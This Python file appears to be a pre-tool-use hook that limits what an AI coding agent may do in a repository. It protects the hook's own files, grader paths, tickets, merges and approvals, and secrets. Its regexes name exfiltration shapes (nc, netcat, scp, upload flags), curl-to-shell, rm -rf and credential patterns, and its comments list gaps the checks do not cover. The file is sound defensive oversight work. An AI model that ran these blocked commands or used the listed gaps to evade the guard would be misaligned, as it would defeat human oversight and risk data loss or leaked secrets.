# with `_` and `-` ignored, wherever it is nested.
_PARENT_KEYS = frozenset({"parent", "parentid", "parentissue", "parentissueid"})


def _parents_set(inp):
    """The parent values this write sets, as "`key: value`" strings. A parent set to null or
    blank sets none (clearing one re-parents nothing). A UUID, a ticket identifier and an
    object are all a parent: the own-ticket rule sees only an identifier, so an epic named
    by its UUID, or inside an object, went past it."""
    named = []
    for k, v in _walk_items(inp):
        if not k or k.lower().replace("_", "").replace("-", "") not in _PARENT_KEYS:
            continue
        if v is None or (isinstance(v, str) and not v.strip()):
            continue
        if isinstance(v, (dict, list)) and not v:
            continue
        named.append("`%s: %s`" % (k, json.dumps(v)[:60]))
    return named


def _tracker_write_guards(kind, inp, cfg, pin, mode, ticket, pinned_id, lane="", tool=""):
    team = str((cfg.get("linear") or {}).get("teamKey") or "").strip().upper()
    ready = _clean_id(((cfg.get("linear") or {}).get("stateIds") or {}).get("ready"))
    targets = _payload_ticket_ids(inp)
    foreign = {t for t in targets if team and not t.startswith(team + "-")}
    # With the marker the lane's rules always hold. A pin is here with it only when our own
    # runner wrote it for the workspace's own ticket, and then its rules hold beside them
    # (_pipeline_guards, KIT-645).
    own = _worktree_ticket() if lane else ""
    verb = _tracker_verb(tool)

    # ── 0. lifecycle-label: supervision labels belong to the dispatcher (§6) ───
    # A WITHHOLDING check, so it is scoped to PINNED sessions and to sessions on a
    # dispatcher's lane (`lane`, B8): a human's ad-hoc session in a configured repo is
    # not the thing being supervised. An EXPIRED pin is still a pin here — a lapsed
    # binding must not hand back the labels.
    if pin or lane:
        owned = _owned_label_hits(inp, cfg)
        if owned:
            block(LIFECYCLE_LABEL_HELP.format(
                labels=", ".join("`" + o + "`" for o in owned)))

    # ── 1. state transition into `ready` — matched by state ID, never by name ──
    if ready and any(_is_ready_id(s, ready) for s in _payload_strings(inp)):
        _approval_guard()
    # …and so a supervised session names a state by ID, or the match above cannot see
    # an approval spelled `state: "Ready"`. A person's session stays as it was.
    if (pin or lane) and verb not in _TRACKER_OTHER_WRITE_TOOLS:
        named = _states_not_by_id(inp, cfg)
        if named:
            block(STATE_BY_ID_HELP.format(values=", ".join(named)))

    # ── 1b. no parent set by a session confined to its own ticket (KIT-566) ───
    # Such a session creates nothing (step 2), so any parent it sets is a re-parent.
    # Planning-style sessions file children under their own epic, and a person's
    # session is not the thing being supervised: neither is asked.
    if kind == "issue-write" and (mode == "ticket" or lane):
        parents = _parents_set(inp)
        if parents:
            block(PARENT_HELP.format(values=", ".join(parents)))

    # ── 2. own-ticket-only writes ─────────────────────────────────────────────
    if mode == "ticket":
        if not pinned_id:
            block(NO_PINNED_TICKET_HELP)          # broken pin → deny every write
        if kind == "issue-create":
            block(CREATE_TICKET_HELP)
        if kind == "issue-write":
            if targets != {pinned_id}:
                if targets:
                    block(OWN_TICKET_HELP.format(
                        ticket=pinned_id, targets=", ".join(sorted(targets))))
                block(OWN_TICKET_UNRESOLVED_HELP.format(ticket=pinned_id))
        elif targets and targets != {pinned_id}:
            # Non-issue writes (comments, attachments) with an UNRESOLVABLE target
            # are deliberately allowed: comments are the contract's required
            # reporting channel (§4) and blocking them would brick every terminal
            # run. Naming someone else's ticket outright is still a block.
            block(OWN_TICKET_HELP.format(
                ticket=pinned_id, targets=", ".join(sorted(targets - {pinned_id}))))
    elif mode in ("planning", "diagnosis", "maintenance"):
        # Team-scoped, not workspace-wide — and the approval guard above still
        # applies to every one of these writes.
        if foreign:
            block(TEAM_SCOPE_HELP.format(
                team=team, mode=mode, targets=", ".join(sorted(foreign))))
    if lane:
        # B8: the account carries the dispatcher's lane marker. These rules hold whatever a
        # pin says, and beside the rules of a pin our own runner wrote (KIT-645, G4). The pinned
        # `ticket` rules, with the own ticket read from the worktree's folder name. An
        # issue write the guard cannot tie to that ticket fails CLOSED, and so does a
        # comment naming any ticket when the folder names none (as a pin with no ticket
        # ID does). A comment with no resolvable target stays allowed (§4 reporting).
        if kind == "issue-create":
            block(LANE_CREATE_HELP.format(marker=lane))
        if (kind == "issue-write" or targets) and targets != {own}:
            block(LANE_OWN_TICKET_HELP.format(
                marker=lane, own=own or "none (the worktree is not named after a ticket)",
                targets=", ".join(sorted(targets - {own}))
                or "a ticket the guard cannot resolve"))
    # No pin and no lane marker (a human's ad-hoc session in a configured repo) → this
    # WITHHOLDING check fails OPEN by design; the approval guard above already failed
    # closed.

    # ── 3. AC integrity — no rewriting your own definition of done ────────────
    mine = pinned_id or own
    if kind == "issue-write" and mine and mine in targets:
        fields = _ac_fields_present(inp)
        if fields:
            block(AC_INTEGRITY_HELP.format(fields=", ".join(fields), ticket=mine))


def _pipeline_guards(tool, inp, cmd) -> None:
    """Contract §2's fixed check order: existence → parse/validate → mode. `cmd` is the shell
    command the call carries, or None (_shell_call)."""
    if not _pipeline_configured():
        return                       # OFF. Nothing that can fail runs before this.
    tool = tool or ""
    mutating = (tool in ("Edit", "Write", "NotebookEdit") or cmd is not None
                or tool.startswith("mcp__"))
    cfg, source = _read_delivery_config()
    if cfg is None:
        # BROKEN → fail closed, but never take the repo hostage: editing
        # `delivery.json` itself stays open so the config can be repaired
        # in-session (the bootstrap-order lesson, docs/LESSONS.md), and reads are
        # untouched so it can be diagnosed.
        if not mutating or _is_delivery_edit(tool, inp):
            return
        block(PIPELINE_BROKEN_HELP.format(source=source or DELIVERY_FILE))

    # A `pinsRoot` inside the repo is a §7 hard-fail, and the one config value whose
    # corruption would let a session write its own pin. Same hostage carve-out.
    bad_pins = _pins_root_inside_repo(cfg)
    if bad_pins:
        if not mutating or _is_delivery_edit(tool, inp):
            return
        block(PINS_ROOT_HELP.format(path=bad_pins))

    # The lane marker FIRST: with it, the lane's rules hold whatever any pin says (see
    # LANE_MARKER_SYSTEM_DIR). A pin our own runner wrote for this workspace's own ticket
    # ADDS the pinned `ticket` rules to them, and never replaces one (KIT-645, G4). Any
    # other pin found there binds nothing and is ignored, and so is a pin store the hook
    # cannot read: the lane's rules hold as they did. A pin the ledger expects and cannot
    # find, and a pin that cannot be parsed or names another worktree, are broken below,
    # as with no marker: each fails closed.
    lane = _lane_marker(cfg)
    pin, pin_status, pin_file = _read_pin(cfg)
    if lane and (pin_status == "unreadable" or (
            pin_status in ("ok", "expired") and not _runner_pin_for(pin, _worktree_ticket()))):
        pin, pin_status, pin_file = None, "ignored", ""
    # A pin the ledger says must be here is MISSING, and a pin store the hook cannot read
    # is UNREADABLE (KIT-674). Either way the binding cannot be checked, so every write
    # fails closed whatever the mode, which the ledger row does not carry. For `missing`
    # the first value is that ledger row, never a pin: nothing below may read it as one.
    if pin_status == "missing":
        if mutating:
            block(PIN_MISSING_HELP.format(
                path=pin_file, dispatch=_ledger_field(pin, "dispatch_id"),
                ticket=_ledger_field(pin, "ticket"), when=_ledger_field(pin, "pinned_at"),
                ledger=os.path.join(_pins_root(cfg), PIN_LEDGER), root=PROJECT_ROOT))
        pin = None
    elif pin_status == "unreadable" and mutating:
        block(PIN_UNREADABLE_HELP.format(what=pin_file, root=PROJECT_ROOT))
    ticket = pin.get("ticket") if (pin and isinstance(pin.get("ticket"), dict)) else None
    mode = str((pin or {}).get("session_mode") or "").strip().lower()
    pinned_id = str((ticket or {}).get("id") or "").strip().upper()

    # An EXPIRED pin is not an absent one (see _read_pin): the session was dispatched
    # with a binding that has lapsed, so in `ticket` mode §2 calls it BROKEN and
    # broken fails closed. The mode is read off the lapsed pin, which is sound
    # because _read_pin verified the worktree before it considered expiry. In the
    # other modes the lapse withholds nothing that was granted: the pin object is
    # still returned, so every constraint it carried below stays on.
    if mutating and (pin_status in ("malformed", "mismatch")
                     or (pin_status == "expired" and mode == "ticket")):
        block(PIN_BROKEN_HELP.format(status=pin_status, path=pin_file, root=PROJECT_ROOT))

    # ── grader-path protection (scoped to PINNED agent sessions) ──────────────
    if pin:
        globs = _grader_globs(cfg)
        if tool in ("Edit", "Write", "NotebookEdit"):
            rel = _repo_rel(inp.get("file_path", "") or inp.get("notebook_path", ""))
            if rel and _matches_any_glob(rel, globs):
                block(GRADER_PATH_HELP.format(path=rel, mode=mode or "pinned"))
        if cmd is not None and _grader_mutate_re(globs).search(_strip_prose(cmd)):
            block(GRADER_PATH_BASH_HELP)

    # ── ticket-branch: the branch must carry the PINNED id, case-insensitively ─
    if (cfg.get("branch") or {}).get("requireTicketId") and pinned_id:
        touches_branch = (
            (tool in ("Edit", "Write", "NotebookEdit")
             and _in_project(inp.get("file_path", "") or inp.get("notebook_path", "")))
            or (cmd is not None and re.search(r"\bgit\s+commit\b", _strip_prose(cmd)))
        )
        if touches_branch:
            branch = _current_branch()
            bt = _branch_ticket(branch)
            if branch and (not bt or bt.upper() != pinned_id):
                block(TICKET_BRANCH_HELP.format(
                    branch=branch, ticket=pinned_id.lower(),
                    suggested=f"feat/{pinned_id.lower()}-<short-kebab-desc>"))

    kind = _tracker_write_kind(tool, inp, cfg)
    if kind:
        _tracker_write_guards(kind, inp, cfg, pin, mode, ticket, pinned_id, lane, tool)


# ── Bash prose-stripping ──────────────────────────────────────────────────────
# ── Commit-checkout guard (KIT-237): a commit is judged where it lands ───────────
# The branch guard above judges the SESSION ROOT's branch. A commit can land in another
# checkout: through a persisted `cd` (the payload's `cwd`), a `cd`/`pushd` earlier on the
# same line, or `git -C <dir> commit`, which the root check's `git commit` pattern never
# even saw. When that checkout is a worktree of this repository, it is judged the same
# way: on `main`/`master`, or on a badly named branch, the commit is blocked. A detached
# HEAD is not judged (its commit lands on no branch), and another repository never is:
# the ops repo commits on its own main by design.
#
# Only ever TIGHTER. These values are model-movable, so they can add a block and never
# lift the root's check. The hook PROCESS's cwd is never read: the desktop app starts
# every hook in the main checkout, so judging it would block every desktop commit (a
# battery case pins this). Not read, so they get past it: `--git-dir`, a `$VAR` or
# `~user` path, and anything the shell lexer cannot follow. Advisory, like every Bash
# guard; branch protection on GitHub stays the durable layer.
COMMIT_CHECKOUT_HELP = (
    "This commit would land in `{checkout}`, {why}. Only your own worktree's branch "
    "takes commits (docs/COLLABORATION.md). Commit there instead:\n"
    "  git -C {root} commit -F <message-file>\n"
    "The usual cause is a persisted `cd` into another checkout, or `git -C` aimed at "
    "one. Prefer absolute paths to your own worktree over `cd`."
)
_GIT_ARG_OPTS = frozenset({"-c", "--git-dir", "--work-tree", "--namespace",
                           "--config-env", "--super-prefix", "--exec-path"})


def _expand_path(text, base):
    """A literal shell path made absolute: `~` and `~/x` from the account database
    (never $HOME), a relative one from `base`. None when it cannot be known."""
    if text == "~" or text.startswith("~/"):
        home = _account()[1]
        if not home:
            return None
        text = home + text[1:]
    elif text.startswith("~"):
        return None
    if not os.path.isabs(text):
        if not base:
            return None
        text = os.path.join(base, text)
    return os.path.normpath(text)


def _commit_checkouts(cmd, cwd):
    """Each directory a `git … commit` on this line runs in. It starts at the payload's
    `cwd`, follows each literal `cd`/`pushd` on the line in order, then the commit's own
    `-C` options. A word the hook cannot know (a `$VAR`, a substitution) drops that
    commit, which is then not judged here."""
    here = cwd if isinstance(cwd, str) and os.path.isabs(cwd) else None
    found = []
    for words in _shell_commands(cmd):
        texts = [w[0] for w in words]
        k = _command_word_index(texts)
        if k is None:
            continue
        head = texts[k].rsplit("/", 1)[-1]
        if head in ("cd", "pushd"):
            arg = next((w for w in words[k + 1:] if not w[0].startswith("-")), None)
            here = None if arg is None or arg[1] else _expand_path(arg[0], here)
            continue
        if head != "git":
            continue
        d, j = here, k + 1
        while j < len(words) and words[j][0].startswith("-"):
            opt = words[j][0]
            if opt == "-C" and j + 1 < len(words):
                d = None if words[j + 1][1] else _expand_path(words[j + 1][0], d)
                j += 2
                continue
            j += 2 if opt in _GIT_ARG_OPTS else 1
        if d and j < len(words) and words[j][0] == "commit":
            found.append(d)
    return found


def _checkout_block(d):
    """The block message for a commit landing in checkout `d`, or "" when it may."""
    top = _git_in(d, "rev-parse", "--show-toplevel")
    if not top:
        return ""
    top = os.path.realpath(top)
    common = _git_common_dir(top)
    if not common or common != _git_common_dir(PROJECT_ROOT):
        return ""                                   # another repository: never judged
    branch = _git_in(top, "rev-parse", "--abbrev-ref", "HEAD") or ""
    if branch in PROTECTED_BRANCHES:
        why = "which is on `%s`, where commits are blocked" % branch
    elif branch and branch != "HEAD" and not BRANCH_NAME_RE.match(branch):
        why = "whose branch `%s` does not match `<type>/<short-kebab-desc>`" % branch
    else:
        return ""
    return COMMIT_CHECKOUT_HELP.format(checkout=top, why=why, root=PROJECT_ROOT)


def _strip_prose(c: str) -> str:
    """v2 (2026-07-03 retro): guards must match OPERATIONS, not PROSE.

    Commit messages and PR titles/bodies passed inline (-m "drop stale rows")
    were false-positiving the destructive-verb patterns below. Strip quoted
    message payloads before scanning; long text via `git commit -F` /
    `--body-file` remains the norm. Message text is inert prose — it is never
    executed — so stripping it loses no protection.
    -[a-z]*m catches combined short flags too (git commit -am / -sm "msg").
    """
    return re.sub(
        r"(-[a-zA-Z]*m|--message|--title|--body|-t|-b)(\s+|=)(\"(?:[^\"\\]|\\.)*\"|'[^']*')",
        r"\1\2''",
        c,
    )


def _dispatch(data) -> None:
    """All tool guards. Runs inside the fail-closed boundary (module docstring)."""
    global PROJECT_ROOT, SELF_PROTECTED

    # Resolve the acting root from THIS payload (see _resolve_root): the anchor is
    # CLAUDE_PROJECT_DIR, widened to the cwd only for a genuine subagent worktree.
    # Done here rather than at import so the decision can read `agent_id`, and so
    # the extra `git rev-parse` runs only when a subagent is actually acting.
    PROJECT_ROOT = _resolve_root(data)
    SELF_PROTECTED = _self_protected_paths()

    tool = data.get("tool_name", "")
    inp = data.get("tool_input", {})
    # The shell command this call carries, whatever the tool is called, and the folder it says
    # it starts in. None when it carries none. Every shell rule below reads `cmd`, and no rule
    # asks the tool's name (KIT-984; a battery case pins it).
    cmd, cmd_dir = _shell_call(tool, inp, data.get("cwd"))

    # Self-protection FIRST — highest-priority block, so its message wins. Claude may
    # not edit the hook files or settings[.local].json themselves; changing them is a
    # human-only terminal step (see SELF_PROTECTED). Covers NotebookEdit too.
    if tool in ("Edit", "Write", "NotebookEdit"):
        _spp = inp.get("file_path", "") or inp.get("notebook_path", "")
        if _is_self_protected(_spp):
            block(SELF_PROTECT_HELP.format(path=os.path.abspath(_spp)))
        # The git metadata store is part of the config anchor: a ref file rewritten
        # with Edit/Write moves it exactly as `git update-ref` would.
        if _in_git_store(_spp):
            block(CONFIG_ANCHOR_HELP)

    # Cross-worktree guard runs for ALL Edit/Write/NotebookEdit (not just in-project),
    # and BEFORE the branch guard — a write into another checkout must be caught even
    # though it is outside PROJECT_ROOT. A NotebookEdit names its file `notebook_path`,
    # so a guard reading only `file_path` never saw it (KIT-673).
    if tool in ("Edit", "Write", "NotebookEdit"):
        _fp = inp.get("file_path", "") or inp.get("notebook_path", "")
        _owner = _owning_worktree(_fp, _worktree_roots()) if _fp else None
        if _owner and _owner != PROJECT_ROOT:  # both realpath'd
            try:
                _suggested = os.path.join(
                    PROJECT_ROOT, os.path.relpath(os.path.realpath(_fp), _owner)
                )
            except Exception:
                _suggested = os.path.join(PROJECT_ROOT, "<same-relative-path>")
            block(CROSS_WORKTREE_HELP.format(owner=_owner, here=PROJECT_ROOT, suggested=_suggested)
                  + _ROOT_NOTE)

    if tool in ("Edit", "Write", "NotebookEdit") and _in_project(
            inp.get("file_path", "") or inp.get("notebook_path", "")):
        branch = _current_branch()
        if branch in PROTECTED_BRANCHES:
            block(BRANCH_HELP.format(branch=branch) + _ROOT_NOTE)
        elif branch and not BRANCH_NAME_RE.match(branch):
            block(BRANCH_NAME_HELP.format(branch=branch) + _ROOT_NOTE)

    if cmd is not None and re.search(r"\bgit\s+commit\b", cmd):
        branch = _current_branch()
        if branch in PROTECTED_BRANCHES:
            block(BRANCH_HELP.format(branch=branch) + _ROOT_NOTE)
        elif branch and not BRANCH_NAME_RE.match(branch):
            block(BRANCH_NAME_HELP.format(branch=branch) + _ROOT_NOTE)
        elif _has_upstream():
            merged = _merged_pr_info(branch)
            if merged:
                block(MERGED_PR_HELP.format(branch=branch, number=merged["number"]))

    # Commit-checkout guard (KIT-237): judge the checkout each commit on the line lands
    # in, from the payload's cwd (or the folder the call opens its shell in), any
    # `cd`/`pushd` and the commit's own `git -C`.
    if cmd is not None and "commit" in cmd:
        for _d in _commit_checkouts(cmd, cmd_dir or data.get("cwd")):
            _why = _checkout_block(_d)
            if _why:
                block(_why)

    # ── Bash, and any other call that carries a shell command ──────────────────
    if cmd is not None:
        scan = _strip_prose(cmd)

        # Self-protection: block any shell mutation of a protected hook file. First
        # guard in the Bash block so its message wins.
        if _SELF_MUTATE_RE.search(scan):
            block(SELF_PROTECT_BASH_HELP)

        # Marker-scrub (KIT-107): a gated kit script run while the line removes or
        # blanks an agent marker. Reads the RAW command through the shell lexer.
        _scrub = _marker_scrub_block(cmd)
        if _scrub:
            block(MARKER_SCRUB_HELP.format(marker=_scrub[0], script=_scrub[1]))

        # Config anchor: writing a protected ref, repointing `origin`, or mutating
        # `.git/**` is human-only (see CONFIG_ANCHOR_HELP). `git config --get
        # remote.origin.url` is a read and stays allowed.
        if (_GIT_STORE_MUTATE_RE.search(scan)
                or any(_r.search(scan) for _r in _REF_WRITE_RES)
                or (_GIT_CONFIG_REMOTE_RE.search(scan)
                    and not _GIT_CONFIG_READ_RE.search(scan))):
            block(CONFIG_ANCHOR_HELP)
        # …and the remote's recorded default, which the stacked-branch guard trusts
        # as a base branch (see _origin_head_write). Reads the RAW command.
        if _origin_head_write(cmd):
            block(CONFIG_ANCHOR_HELP)

        # Block rm -rf / rm -fr / rm --recursive.
        # The short-flag run must START an argument token — (?:^|[\s'"]) before the
        # dash — because unanchored, interior dashes in FILENAMES matched too and
        # false-blocked plain `rm`: probe-future-date.ts (-futur ~ -f..r),
        # build-for-prod.txt (-for). Real spellings (rm -rf,
        # -fr, -irf, quoted '-rf', --recursive) still block.
        # Case-insensitive so `-Rf`/`-fR` block too, and a third arm catches the
        # flags split across separate tokens (`rm -r -f x`).
        if re.search(r"\brm\b[^#\n;&|]*(?:^|[\s'\"])-[a-z]*r[a-z]*f", scan, re.I) or \
           re.search(r"\brm\b[^#\n;&|]*(?:^|[\s'\"])-[a-z]*f[a-z]*r", scan, re.I) or \
           re.search(r"\brm\b[^#\n;&|]*--recursive", scan) or \
           (re.search(r"\brm\b[^#\n;&|]*(?:^|[\s'\"])-[a-z]*r", scan, re.I) and
            re.search(r"\brm\b[^#\n;&|]*(?:^|[\s'\"])-[a-z]*f", scan, re.I)):
            block(
                "rm -rf / rm --recursive detected — use specific paths or ask the user to confirm."
            )

        # Block curl/wget piped directly to a shell
        if re.search(
            r"(curl|wget)\s[^|\n]*\|\s*(bash|sh|zsh|fish|python3?|ruby|perl)", scan
        ):
            block(
                "Piping curl/wget into a shell is a supply-chain risk. "
                "Download first, inspect, then run."
            )

        # Install guard: a session installs only what a lockfile already pins (see
        # INSTALL_HELP). Reads the RAW command through the shell lexer, in the folder the
        # call says its shell starts in.
        if INSTALL_GUARD_ON:
            _install = _install_block(cmd, cmd_dir or data.get("cwd"))
            if _install:
                block(_install)

        # Block staging reference dirs or real .env files.
        # `planning/` is this kit's default name for a gitignored reference-material
        # dir (licensed specs, exports, scratch notes). If your project names it
        # differently, update this pattern AND .gitignore AND .husky/pre-commit AND
        # the app CI's forbidden-paths grep together — every layer must agree.
        if re.search(r"\bgit\s+add\b[^#\n;&|]*(planning/|\.env(?!\.example))", scan):
            block(
                "Staging planning/ or .env files is forbidden — "
                "these paths are gitignored to prevent leaks."
            )

        # Push guard v2 (2026-07-03 retro): protect main/master from ANY
        # push; elsewhere allow the safe `--force-with-lease` (refuses to clobber
        # unseen remote commits) but block bare `--force`/`-f`. GitHub branch
        # protection is the server-side backstop for anything this heuristic misses.
        _push = re.search(r"\bgit\s+push\b([^#\n;&|]*)", scan)
        if _push:
            _seg = _push.group(1)
            if re.search(r"[\s:](main|master)(?![\w./-])", _seg):
                block("Pushing to main/master is not allowed. Use a feature branch + PR.")
            if re.search(r"(^|\s)--force(?!-with-lease\b)\b", _seg) or re.search(
                r"(^|\s)-f\b", _seg
            ):
                block(
                    "Bare --force/-f push is blocked — use `git push --force-with-lease`, "
                    "which refuses to overwrite remote commits you haven't seen."
                )
            branch = _current_branch()
            if branch not in PROTECTED_BRANCHES and _has_upstream():
                merged = _merged_pr_info(branch)
                if merged:
                    block(MERGED_PR_HELP.format(branch=branch, number=merged["number"]))

        # Stacked branches (see the guard's block comment): cutting a branch whose
        # start carries another feature branch's unmerged work, bringing such work
        # in (merge / pull / rebase onto it / push into it), or basing a PR on a
        # non-base branch. Bringing the BASE in stays allowed — the conflict loop
        # depends on it. Reads the RAW command: the guard has its own quote-aware
        # lexer, and prose-stripping would erase a quoted start point.
        _stack = _stacked_branch_block(cmd, cmd_dir)
        if _stack:
            _stack_tpl, _stack_kw = _stack
            block(_stack_tpl.format(base=_preferred_base(), **_stack_kw))

        # Merging a PR (with or without --auto) is the HUMAN's action only — Claude
        # opens PRs and stops there (near-miss 2026-07-03: `gh pr merge
        # --auto` was briefly used on Claude-opened PRs before being corrected;
        # auto-merge still means the agent caused the merge). `--disable-auto` is
        # exempted since it only *undoes* an auto-merge, never causes one.
        _gh_merge = re.search(r"\bgh\s+pr\s+merge\b([^#\n;&|]*)", scan)
        if _gh_merge and "--disable-auto" not in _gh_merge.group(1):
            block(
                "`gh pr merge` (including --auto) is not allowed — merging PRs is "
                "the human's action only. Open the PR (`gh pr create`) and stop "
                "there. (`gh pr merge --disable-auto` is still allowed, to undo an "
                "auto-merge that shouldn't have been enabled.)"
            )
        # The same merge sent straight to the API (KIT-897): a write to
        # /pulls/<n>/merge, or a GraphQL mutation that merges, auto-merges or queues a PR.
        _api_merge = _api_merge_in(scan)
        if _api_merge:
            block(API_MERGE_HELP.format(why=_API_MERGE_WHY[_api_merge]))

        # Approving a pull request is a SIGNAL TO A HUMAN that someone else looked at
        # the work — the same class of action as merging it, and the same answer.
        _approval = _self_approval_in(scan)
        if _approval:
            block(SELF_APPROVAL_HELP.format(why=_SELF_APPROVAL_WHY[_approval]))

        # Applying (or removing) a protected label is an ACKNOWLEDGEMENT, and an
        # acknowledgement is the human's action for the same reason a merge is:
        # it grants permission to the very change the session is proposing.
        _bad_label = _protected_label_in(scan)
        if _bad_label:
            block(PROTECTED_LABEL_HELP.format(label=_bad_label))

        # ── Secret-file read/source guard — path target, not reader verbs ──────
        # (see SENSITIVE_PATH_RE above; deliberately whole-command, so a secret
        # path in a LATER chained command still blocks.)
        if SENSITIVE_PATH_RE.search(scan):
            block(
                "This command references a secret file (.env / *.pem / *.key / "
                "id_rsa / credentials). Reading, sourcing, or dumping secrets into "
                "the shell is not allowed — reference values by env-var NAME only. "
                "(.env.example is fine.)"
            )

        # ── Egress / exfiltration guard (see EGRESS_ALLOW_SUFFIXES above) ──────
        if NET_TOOL_RE.search(scan):
            unknown = sorted({h for h in _egress_hosts(scan) if not _host_allowlisted(h)})
            if unknown:
                exfil_shape = (
                    re.search(r"(?<![\w-])(?:-d|--data|--data-\w+|--post-\w+|-F|--form|-T|--upload-file)(?![\w-])", scan)
                    or re.search(r"(?<![\w-])-X\s*(?:POST|PUT|PATCH)(?![\w-])", scan, re.IGNORECASE)
                    or re.search(r"[=\s]@[\w./~+-]+", scan)  # curl @file payload
                    # $VAR spliced into the URL's QUERY/FRAGMENT — where a spliced
                    # secret actually rides. Deliberately not "any $ in the URL":
                    # that blocked ordinary versioned downloads such as
                    # `curl -O https://dl.example.com/${VERSION}/pkg.tgz`.
                    or re.search(r"://[^\s'\"]*[?&#][^\s'\"]*\$", scan)
                    or re.search(r"(?<![\w-])(?:scp|sftp|nc|ncat|netcat)(?![\w-])", scan)  # inherently outbound
                )
                if exfil_shape:
                    block(
                        "Egress blocked — a network tool is targeting a non-allowlisted "
                        "host ({hosts}) with an upload/data flag, an @file payload, a "
                        "$var-in-URL, or a raw socket/scp push. This is the shape of "
                        "data exfiltration. Allowed hosts: localhost, *.github.com, "
                        "*.githubusercontent.com, *.anthropic.com, *.npmjs.org (plus "
                        "any stack-specific entries). Plain downloads from a trusted "
                        "host are fine.".format(hosts=", ".join(unknown))
                    )

    # ── A merge, an approval or a protected label with no shell in sight ───────
    # A code host's, a tracker's or the app's own tool (KIT-984): see _connected_tool_block.
    _by_tool = _connected_tool_block(tool, inp)
    if _by_tool:
        block(_by_tool)

    # ── Read ──────────────────────────────────────────────────────────────────
    if tool == "Read":
        path = inp.get("file_path", "")
        basename = os.path.basename(path)

        if re.match(r"^\.env", basename) and not basename.endswith(".example"):
            block(
                f"Reading {basename} is blocked — it may contain real secrets. "
                "Reference env vars by name only."
            )
        if re.search(r"\.(pem|key)$", basename):
            block(f"Reading {basename} is blocked — private key files are off-limits.")
        if SENSITIVE_BASENAME_RE.search(basename):
            block(
                f"Reading {basename} is blocked — SSH keys and cloud credential "
                "files are off-limits. Reference secrets by env-var name only."
            )

    # ── Edit / Write ──────────────────────────────────────────────────────────
    # A NotebookEdit is judged here exactly as an Edit is: its file is `notebook_path`
    # and its text is the cell's `new_source` (KIT-673).
    if tool in ("Edit", "Write", "NotebookEdit"):
        path = inp.get("file_path", "") or inp.get("notebook_path", "")
        basename = os.path.basename(path)

        # Block writing to real .env files
        if re.match(r"^\.env", basename) and not basename.endswith(".example"):
            block(
                f"Writing to {basename} is blocked. "
                "Only .env.example (with placeholder values) is committed."
            )
        # Block writing SSH-key / cloud-credential files
        if SENSITIVE_BASENAME_RE.search(basename):
            block(
                f"Writing {basename} is blocked — SSH keys and cloud credential "
                "files are human-managed; Claude never creates or edits them."
            )

        # Block embedding secret values in any file content
        content = (inp.get("new_string", "") or inp.get("content", "")
                   or inp.get("new_source", ""))
        SECRET_PATTERNS = [
            (r"sk-ant-[a-zA-Z0-9\-_]{20,}", "Anthropic API key (sk-ant-…)"),
            (r"(?:supabase|postgres)://[^:@\s]+:[^@\s]{8,}@", "DB connection string with password"),
            (r"-----BEGIN (?:RSA |EC )?PRIVATE KEY-----", "Private key block"),
            (r"(?:AKID|AKIA)[A-Z0-9]{16}", "AWS access key"),
            (r"gh[pousr]_[A-Za-z0-9_]{36,}", "GitHub personal access token"),
            (r"eyJ[a-zA-Z0-9_-]{20,}\.[a-zA-Z0-9_-]{20,}\.[a-zA-Z0-9_-]{20,}", "JWT token value"),
            # OpenAI keys (KIT-42): today's project, service-account and admin keys carry a
            # kind and hyphens; a legacy key is 32+ letters and digits. `\b` keeps a word that
            # merely ends in "sk" (desk-, task-) from reading as a key.
            (r"\bsk-(?:proj|svcacct|admin)-[A-Za-z0-9_-]{20,}", "OpenAI API key (sk-proj-…)"),
            (r"\bsk-[A-Za-z0-9]{32,}", "OpenAI legacy API key (sk-…)"),
            # The pipeline's own credentials (KIT-683): the tracker's API key, Slack's bot,
            # user and app-level tokens, and GitHub's fine-grained token, which the
            # gh[pousr]_ shape above does not match. Each mirrors the secret scan's rule for
            # it. scripts/secret_shapes.py is the one list: the hook battery checks this
            # guard against it, and the scanner's selftest checks the real rules.
            (r"\blin_api_[A-Za-z0-9_]{32,}", "Linear API key (lin_api_…)"),
            (r"\b(?:xoxb|xoxp|xapp|xoxa|xoxo|xoxr)-(?:\d-)?(?:[A-Za-z0-9]{1,40}-)+"
             r"[A-Za-z0-9]{1,40}\b", "Slack token (xoxb-, xoxp-, xapp-…)"),
            (r"\bgithub_pat_[A-Za-z0-9_]{82}", "GitHub fine-grained token (github_pat_…)"),
            # Extension point: add patterns for providers YOUR project uses, and a battery
            # case in test_hooks.py for every pattern you add.
        ]
        for pattern, label in SECRET_PATTERNS:
            if re.search(pattern, content):
                block(
                    f"Secret value pattern detected in file content ({label}). "
                    "Reference secrets by env var name only — never embed values."
                )

    # ════════════════════════════════════════════════════════════════════════
    # 2. STACK-SPECIFIC GUARDS — Supabase / Postgres
    #    Replace this section for your datastore. Keep the shape: the LOCAL
    #    (disposable) instance stays unguarded so routine resets are
    #    frictionless; the REMOTE (irreplaceable) instance gets hard blocks on
    #    destructive ops.
    # ════════════════════════════════════════════════════════════════════════
    if cmd is not None:
        scan = _strip_prose(cmd)

        # `supabase db reset` wipes the database. Local (Docker) is fine; --linked /
        # --db-url target a REMOTE db and would destroy it.
        if re.search(r"\bsupabase\b[^#\n]*\bdb\s+reset\b", scan) and \
           re.search(r"--linked\b|--db-url\b", scan):
            block(
                "`supabase db reset` against a linked/remote database wipes it. "
                "Only the local (Docker) reset is allowed; change prod via reviewed, "
                "reversible migrations."
            )

        # Deleting a hosted Supabase project is irreversible.
        if re.search(r"\bsupabase\b[^#\n]*\bprojects?\s+delete\b", scan):
            block("`supabase projects delete` is irreversible and is not allowed.")

        # Raw destructive SQL (DROP / TRUNCATE / DELETE) aimed at a NON-localhost
        # Postgres host — e.g. psql against a remote connection string. A postgres
        # URL whose host is not localhost/127.0.0.1 alongside a destructive verb
        # is blocked.
        if re.search(r"\b(drop|truncate|delete)\b", scan, re.IGNORECASE) and re.search(
            r"postgres(?:ql)?://[^\s'\"]*@(?!(?:localhost|127\.0\.0\.1|0\.0\.0\.0))",
            scan,
            re.IGNORECASE,
        ):
            block(
                "Destructive SQL (DROP/TRUNCATE/DELETE) against a remote database is "
                "blocked. Run destructive changes only on the local DB, via migrations."
            )

    # ═════════════════════════════════════════════════════════════════════════
    # 1b. PIPELINE GUARDS — LAST, so every universal guard's message wins over
    #     a pipeline one, and so the whole section is a no-op `stat` plus one local
    #     `git cat-file` for the projects (most of them) that never adopted it.
    # ═════════════════════════════════════════════════════════════════════════
    _pipeline_guards(tool, inp, cmd)


# ── Entry point ───────────────────────────────────────────────────────────────
# Everything below runs inside the deadline's catch (KIT-684): a call the hook could not
# judge in time is refused. Past this line the deadline unwinds, killing the subprocess
